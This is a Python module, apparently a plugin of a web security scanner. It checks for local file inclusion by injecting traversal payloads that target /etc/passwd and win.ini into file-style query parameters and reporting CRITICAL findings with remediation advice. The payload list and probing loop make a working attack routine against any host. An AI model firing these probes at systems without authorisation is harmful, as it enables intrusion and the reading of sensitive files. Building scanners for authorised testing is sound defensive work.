"""Local file inclusion / path traversal probes."""
from __future__ import annotations

import re
import urllib.parse

from core.config import LFI_PARAMS, LFI_SIGNATURES
from core.context import Context
from core.report import Finding

NAME = "lfi"
DESCRIPTION = "Path traversal and local file inclusion indicators"

TRAVERSALS = [
    "../../../../etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//....//etc/passwd",
    "..\\..\\..\\..\\windows\\win.ini",
    "..%5c..%5c..%5c..%5cwindows%5cwin.ini",
    "/etc/passwd",
]


def run(ctx: Context) -> list[Finding]:
    findings: list[Finding] = []
    targets = _candidate_urls(ctx)
    if not targets:
        return [Finding(NAME, "No LFI candidates", "INFO",
                        "No file-style parameters found on the home page.", url=ctx.base)]

    tested = 0
    for url, param in targets:
        for payload in TRAVERSALS:
            attack_url = _replace(url, param, payload)
            r = ctx.client.get(attack_url)
            tested += 1
            if r is None:
                continue
            body = r.text or ""
            for sig in LFI_SIGNATURES:
                if sig.lower() in body.lower():
                    findings.append(Finding(
                        module=NAME,
                        title=f"Path traversal indicator in '{param}'",
                        severity="CRITICAL",
                        detail="Local file content appears in the response.",
                        evidence=_snippet(body, sig),
                        remediation="Use fixed file identifiers; never pass client input to file APIs.",
                        url=attack_url,
                    ))
                    break
            else:
                continue
            break

    if not findings:
        findings.append(Finding(NAME, "No traversal indicators", "INFO",
                                f"{tested} probes sent.", url=ctx.base))
    return findings


def _candidate_urls(ctx: Context) -> list[tuple[str, str]]:
    homepage = ctx.ensure_homepage()
    out: list[tuple[str, str]] = []
    seen = set()
    hrefs = re.findall(r'(?:href|action|src)=["\']([^"\']+)["\']', homepage, re.I)
    for href in hrefs:
        if href.startswith(("mailto:", "tel:", "javascript:", "#")):
            continue
        absolute = urllib.parse.urljoin(ctx.base + "/", href)
        parsed = urllib.parse.urlsplit(absolute)
        if parsed.hostname and parsed.hostname != ctx.host:
            continue
        for name, _ in urllib.parse.parse_qsl(parsed.query, keep_blank_values=True):
            if name.lower() not in LFI_PARAMS:
                continue
            key = (parsed.path, name)
            if key in seen:
                continue
            seen.add(key)
            clean = urllib.parse.urlunsplit((ctx.scheme, parsed.netloc, parsed.path, parsed.query, ""))
            out.append((clean, name))
    return out


def _replace(url: str, param: str, value: str) -> str:
    parsed = urllib.parse.urlsplit(url)
    query = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
    query = [(k, value if k == param else v) for k, v in query]
    if not any(k == param for k, _ in query):
        query.append((param, value))
    # Already-encoded payloads should not be double-encoded.
    pairs = []
    for k, v in query:
        if k == param and "%" in value:
            pairs.append(f"{urllib.parse.quote(k)}={value}")
        else:
            pairs.append(f"{urllib.parse.quote(k)}={urllib.parse.quote(str(v))}")
    return urllib.parse.urlunsplit((parsed.scheme, parsed.netloc, parsed.path, "&".join(pairs), ""))


def _snippet(body: str, needle: str, limit: int = 220) -> str:
    idx = body.lower().find(needle.lower())
    if idx == -1:
        return ""
    return re.sub(r"\s+", " ", body[max(0, idx - 60): idx + 140])[:limit]
